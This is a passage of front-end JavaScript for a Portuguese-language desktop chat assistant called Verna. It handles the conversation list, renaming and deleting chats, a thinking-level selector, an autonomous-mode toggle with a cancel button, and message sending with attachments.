  scrollToBottom("auto");
  window.dispatchEvent(new CustomEvent('verna:conversation', {detail: {id: conversaAtivaId, session: recovery}}));
  if (page && position?.anchor_id && !position.follow && !chatScroll.querySelector(`[data-message-id="${Number(position.anchor_id)}"]`)) {
    const cid = conversaAtivaId;
    window.vernaWorkspace.call('message_locate', {message_id:position.anchor_id}).then(async target => {
      if (renderVersion !== historyRenderVersion || target.conversation_id !== cid || cid !== conversaAtivaId) return;
      await loadEarlierMessages(target.message_index);
      if (renderVersion !== historyRenderVersion || cid !== conversaAtivaId) return;
      const anchor = chatScroll.querySelector(`[data-message-id="${Number(position.anchor_id)}"]`);
      if (anchor) chatScroll.scrollTop += anchor.getBoundingClientRect().top - chatScroll.getBoundingClientRect().top - position.anchor_offset;
    }).catch(()=>{});
  }
  window.vernaDiagnostics?.end(diagnostic);
}

function formatarHoraRelativa(timestampSegundos) {
  if (!timestampSegundos) {
    return "";
  }

  const diffMs = Date.now() - timestampSegundos * 1000;
  const diffMin = Math.floor(diffMs / 60000);

  if (diffMin < 1) return "agora";
  if (diffMin < 60) return `${diffMin}min`;

  const diffHoras = Math.floor(diffMin / 60);
  if (diffHoras < 24) return `${diffHoras}h`;

  const diffDias = Math.floor(diffHoras / 24);
  return `${diffDias}d`;
}

let conversasCache = [];
let termoBuscaConversas = "";

function renderizarConversas(conversas) {
  window.vernaDiagnostics?.count('conversation-list');
  conversasCache = conversas || [];
  convList.innerHTML = "";

  const termo = termoBuscaConversas.trim().toLocaleLowerCase();
  const projectFilter = document.getElementById('projectFilter')?.value ?? 'all';
  const filtradas = conversasCache.filter((conv) =>
    (projectFilter === 'all' || (conv.project_id || '') === projectFilter) &&
    (!termo || `${conv.titulo || ""} ${conv.preview || ""}`.toLocaleLowerCase().includes(termo))
  );

  if (!filtradas.length) {
    const vazio = document.createElement("div");
    vazio.className = "conv-item-preview";
    vazio.textContent = termo ? "Nenhuma conversa encontrada" : "Crie uma conversa para começar.";
    convList.appendChild(vazio);
  }

  // Without a search, the list reads by date: Hoje, Ontem, Últimos 7 dias, Mais antigas.
  const inicioHoje = new Date(); inicioHoje.setHours(0, 0, 0, 0);
  const grupoDe = (segundos) => {
    if (!segundos) return "Mais antigas";
    const ms = segundos * 1000, dia = 86400000;
    if (ms >= inicioHoje.getTime()) return "Hoje";
    if (ms >= inicioHoje.getTime() - dia) return "Ontem";
    if (ms >= inicioHoje.getTime() - 6 * dia) return "Últimos 7 dias";
    return "Mais antigas";
  };
  let grupoAtual = null;

  for (const conv of filtradas) {
    if (!termo) {
      const grupo = grupoDe(conv.atualizado_em);
      if (grupo !== grupoAtual) {
        grupoAtual = grupo;
        const cabecalho = document.createElement("div");
        cabecalho.className = "conv-group";
        cabecalho.textContent = grupo;
        convList.appendChild(cabecalho);
      }
    }
    const item = document.createElement("div");
    item.className = "conv-item" + (conv.id === conversaAtivaId ? " active" : "");
    item.dataset.id = conv.id;

    const corpo = document.createElement("div");
    corpo.className = "conv-item-body";
    corpo.tabIndex = 0;
    corpo.setAttribute('role', 'button');
    corpo.setAttribute('aria-label', conv.titulo || 'Conversa');
    if (conv.id === conversaAtivaId) corpo.setAttribute('aria-current', 'page');
    corpo.addEventListener('keydown', event => {
      if (event.target !== corpo) return;
      if (event.key === 'Enter' || event.key === ' ') { event.preventDefault(); corpo.click(); }
      if (event.key === 'F2') { event.preventDefault(); iniciarRenomeacao(titulo, conv); }
    });

    const titulo = document.createElement("span");
    titulo.className = "conv-item-title";
    titulo.textContent = conv.titulo;
    titulo.title = conv.titulo;

    const preview = document.createElement("span");
    preview.className = "conv-item-preview";
    preview.textContent = conv.preview || formatarHoraRelativa(conv.atualizado_em);

    corpo.appendChild(titulo);
    corpo.appendChild(preview);

    const delBtn = document.createElement("button");
    delBtn.className = "conv-item-delete";
    delBtn.type = "button";
    delBtn.textContent = "✕";
    delBtn.title = "Excluir conversa";

    corpo.addEventListener("click", () => {
      if (conv.id !== conversaAtivaId) {
        selecionarConversa(conv.id);
      }
    });

    titulo.addEventListener("dblclick", (event) => {
      event.stopPropagation();
      iniciarRenomeacao(titulo, conv);
    });

    delBtn.addEventListener("click", (event) => {
      event.stopPropagation();
      excluirConversa(conv.id).catch(error => window.vernaWorkspace?.toast(error.message || String(error)));
    });

    item.appendChild(corpo);
    item.appendChild(delBtn);
    convList.appendChild(item);
  }
}

convSearch.addEventListener("input", () => {
  termoBuscaConversas = convSearch.value;
  renderizarConversas(conversasCache);
});

function iniciarRenomeacao(spanTitulo, conv) {
  const input = document.createElement("input");
  input.className = "conv-item-title";
  input.type = "text";
  input.value = conv.titulo;

  spanTitulo.replaceWith(input);
  input.focus();
  input.select();

  const confirmar = async () => {
    const novoTitulo = input.value.trim();
    if (novoTitulo && novoTitulo !== conv.titulo) {
      const conversas = await window.pywebview.api.renomear_conversa(conv.id, novoTitulo);
      renderizarConversas(conversas);
    } else {
      renderizarConversas(await window.pywebview.api.listar_conversas());
    }
  };

  input.addEventListener("blur", confirmar);
  input.addEventListener("keydown", (event) => {
    if (event.key === "Enter") {
      input.blur();
    } else if (event.key === "Escape") {
      input.value = conv.titulo;
      input.blur();
    }
  });
}

function limparAnexosPendentes() {
  anexosSelecionados = [];
  renderizarAnexos();
}

async function selecionarConversa(id) {
  if (document.body.classList.contains('busy')) return;
  const diagnostic=window.vernaDiagnostics?.start('conversation-switch');
  saveReadingPosition();
  await window.vernaSession?.flush();
  if (window.vernaWorkspace?.recording) { window.vernaWorkspace.toast('Pare a gravação antes de trocar de conversa.'); return; }
  const resultado = await window.pywebview.api.selecionar_conversa(id);
  if (!resultado) {
    return;
  }

  conversaAtivaId = resultado.ativa_id;
  limparAnexosPendentes();
  document.getElementById('contextUsage').textContent = contextUsage.get(conversaAtivaId) || 'ctx —';
  carregarMensagens(resultado.mensagens, resultado.ui_session, resultado.history_page);
  renderizarConversas(await window.pywebview.api.listar_conversas());
  window.vernaWorkspace?.refresh();
  input.focus();
  window.vernaDiagnostics?.end(diagnostic);
}

let deletingChat = false;
async function excluirConversa(id) {
  if (document.body.classList.contains('busy')) return;
  if (window.vernaWorkspace?.recording) { window.vernaWorkspace.toast('Pare a gravação antes de excluir uma conversa.'); return; }
  const dialog = document.getElementById('deleteChatDialog');
  // close() clears .open before dispatching 'close'. Keep the request owner
  // until the decision has been consumed and the bridge has returned.
  if (dialog.open || deletingChat) return;
  deletingChat = true;
  try {
    dialog.returnValue = 'cancel';
    dialog.showModal();
    const decision = await new Promise(resolve =>
      dialog.addEventListener('close', () => resolve(dialog.returnValue), {once: true}));
    if (decision !== 'delete' || document.body.classList.contains('busy')) return;
    await deleteConfirmedChat(id);
  } finally {
    deletingChat = false;
  }
}

async function deleteConfirmedChat(id) {
  const eraAtiva = id === conversaAtivaId;

  const resultado = await window.pywebview.api.excluir_conversa(id);

  conversaAtivaId = resultado.ativa_id;
  renderizarConversas(resultado.conversas);

  if (eraAtiva) {
    limparAnexosPendentes();
    carregarMensagens(resultado.mensagens, null, resultado.history_page);
  }
  window.vernaWorkspace?.refresh();
}

convNewBtn.addEventListener("click", async () => {
  if (document.body.classList.contains('busy')) return;
  saveReadingPosition();
  await window.vernaSession?.flush();
  if (window.vernaWorkspace?.recording) { window.vernaWorkspace.toast('Pare a gravação antes de criar outra conversa.'); return; }
  const resultado = await window.pywebview.api.nova_conversa();
  conversaAtivaId = resultado.ativa_id;
  const projectId = document.getElementById('projectFilter')?.value;
  if (projectId && projectId !== 'all' && window.vernaWorkspace) {
    await window.vernaWorkspace.call('project_assign', {project_id: projectId});
    resultado.conversas = await window.pywebview.api.listar_conversas();
  }
  limparAnexosPendentes();
  carregarMensagens(resultado.mensagens, null, resultado.history_page);
  renderizarConversas(resultado.conversas);
  window.vernaWorkspace?.refresh();
  input.focus();
});

async function inicializarConversas() {
  const resultado = await window.pywebview.api.iniciar();
  conversaAtivaId = resultado.ativa_id;
  limparAnexosPendentes();
  carregarMensagens(resultado.mensagens, resultado.ui_session, resultado.history_page);
  window.vernaSession?.recovered(resultado.recovery);
  renderizarConversas(resultado.conversas);
}

window.addEventListener("pywebviewready", () => {
  inicializarConversas().then(() => window.vernaWorkspace?.refresh());
  inicializarNivelThinking();
});


// =====================================================
// NÍVEL DE THINKING
// =====================================================

thinkingSelect.addEventListener("change", () => {
  window.pywebview.api.definir_nivel_thinking(thinkingSelect.value);
});

async function inicializarNivelThinking() {
  try {
    const opcoes = await window.pywebview.api.obter_opcoes_nivel_thinking();
    if (Array.isArray(opcoes) && opcoes.length) {
      thinkingSelect.replaceChildren(...opcoes.map((opcao) => {
        const item = document.createElement("option");
        item.value = opcao.value;
        item.textContent = opcao.label;
        return item;
      }));
    }
    const nivelAtual = await window.pywebview.api.obter_nivel_thinking();
    if ([...thinkingSelect.options].some((opcao) => opcao.value === nivelAtual)) {
      thinkingSelect.value = nivelAtual;
    } else if (thinkingSelect.options.length) {
      thinkingSelect.value = thinkingSelect.options[0].value;
      window.pywebview.api.definir_nivel_thinking(thinkingSelect.value);
    }
  } catch (error) {
    console.error(error);
  }
}


// =====================================================
// MODO AUTÔNOMO
// =====================================================

let modoAutonomoAtivo = false;
let tarefaAutonomaEmAndamento = false;

autonomoSwitch.addEventListener("change", () => {
  if (tarefaAutonomaEmAndamento) {
    // não deixa desligar o modo no meio de uma tarefa já rodando
    autonomoSwitch.checked = true;
    return;
  }

  modoAutonomoAtivo = autonomoSwitch.checked;

  input.placeholder = modoAutonomoAtivo
    ? "Descreva a tarefa — ela vai trabalhar sozinha até terminar..."
    : "Escreva pra Verna...";
});

document.addEventListener('keydown', event => {
  if (event.ctrlKey && !event.altKey && event.key.toLowerCase() === 's' && document.body.classList.contains('busy')) {
    event.preventDefault();
    if (!autonomoCancelBtn.disabled) autonomoCancelBtn.click();
  }
});

autonomoCancelBtn.addEventListener("click", async () => {
  autonomoCancelBtn.disabled = true;
  try {
    setStatus("thinking", "Cancelando...");
    await window.pywebview.api.cancelar_modo_autonomo(conversaAtivaId);
    window.vernaExperience?.cancelRequested();
  } catch (error) {
    window.vernaWorkspace?.toast('Não foi possível solicitar a interrupção: ' + error.message, {type:'error'});
  } finally {
    autonomoCancelBtn.disabled = false;
  }
});

// =====================================================
// ENVIAR MENSAGEM
// =====================================================

composer.addEventListener("submit", async (event) => {
  event.preventDefault();


  const texto = input.value.trim();
  if(anexosSelecionados.some(a=>a.supported===false)){window.vernaWorkspace?.toast('Remova os anexos incompatíveis antes de enviar.',{type:'warning'});return;}
  const temAnexos = anexosSelecionados.length > 0;
  if (document.body.classList.contains('busy')) return;

  if (!texto && !temAnexos) {
    return;
  }

  const textoParaEnviar = texto || "Dá uma olhada nesse anexo.";

  // mensagem do usuário aparece com o puff definido no CSS
  const anexosDaMensagem = anexosSelecionados.slice();
  addMessage('user', textoParaEnviar, chatScroll, {attachments: anexosDaMensagem});

  anexosSelecionados = [];
  renderizarAnexos();

  input.value = "";
  input.dispatchEvent(new Event('input'));
  window.vernaExperience?.generationStart();

  const rodandoAutonomo = modoAutonomoAtivo;
  const sendingConversationId = conversaAtivaId;
  activeTextGeneration = ++textGeneration;

  // Keep the composer available to draft the next message during generation.
  sendBtn.disabled = true;
  window.vernaIcons.setButton(sendBtn, 'loader', 'Gerando…', true);
  attachBtn.disabled = true;
  autonomoSwitch.disabled = true;
  document.body.classList.add("busy");

  autonomoCancelBtn.hidden = false;
  if (rodandoAutonomo) tarefaAutonomaEmAndamento = true;


  setStatus(
    "thinking",
    rodandoAutonomo ? "Trabalhando sozinha..." : "Pensando"
  );

  streamPensamento = null;


  scrollToBottom("smooth", true);  // Sending always returns to the latest message.


  try {
    const resposta = rodandoAutonomo
      ? await window.pywebview.api.enviar_mensagem_autonoma(
          textoParaEnviar,
          anexosDaMensagem.map((a) => a.path),
          pesquisaProfundaAtiva,
          activeTextGeneration,
          window.takeAutoPermission?.()
        )
      : await window.pywebview.api.enviar_mensagem(
          textoParaEnviar,
          anexosDaMensagem.map((a) => a.path),
          pesquisaProfundaAtiva,
          activeTextGeneration
        );


    // resposta final (não a narração de progresso) também recebe o puff
    clearTextPreview();
    if (sendingConversationId === conversaAtivaId) {
      addMessage("assistant", resposta);
      ownRenderedRequests.add(activeTextGeneration);
      if (ownRenderedRequests.size > 200) ownRenderedRequests.delete(ownRenderedRequests.values().next().value);
    }
    await window.vernaMessages?.sync();
    window.vernaExperience?.generationEnd('Resposta recebida');
    window.vernaWorkspace?.refresh();
    renderizarConversas(await window.pywebview.api.listar_conversas());

  } catch (error) {
    clearTextPreview();
    window.vernaExperience?.generationEnd('Erro');

    addMessage(
      "assistant",
      "Deu erro tentando falar com o modelo."
    );


    console.error(error);

  } finally {
    flushThoughts();
    clearTextPreview();
    activeTextGeneration = null;

    streamPensamento = null;

    setStatus(
      "",
      "Ociosa"
    );


    input.disabled = false;
    sendBtn.disabled = false;
    window.vernaIcons.setButton(sendBtn, 'arrowUp', 'Enviar mensagem', true);
    attachBtn.disabled = false;
    autonomoSwitch.disabled = false;
    document.body.classList.remove("busy");

    tarefaAutonomaEmAndamento = false;
    autonomoCancelBtn.hidden = true;


    input.focus();


    scrollToBottom("smooth");
  }
});


// =====================================================
// ESTADO INICIAL
// =====================================================

scrollToBottom("auto");
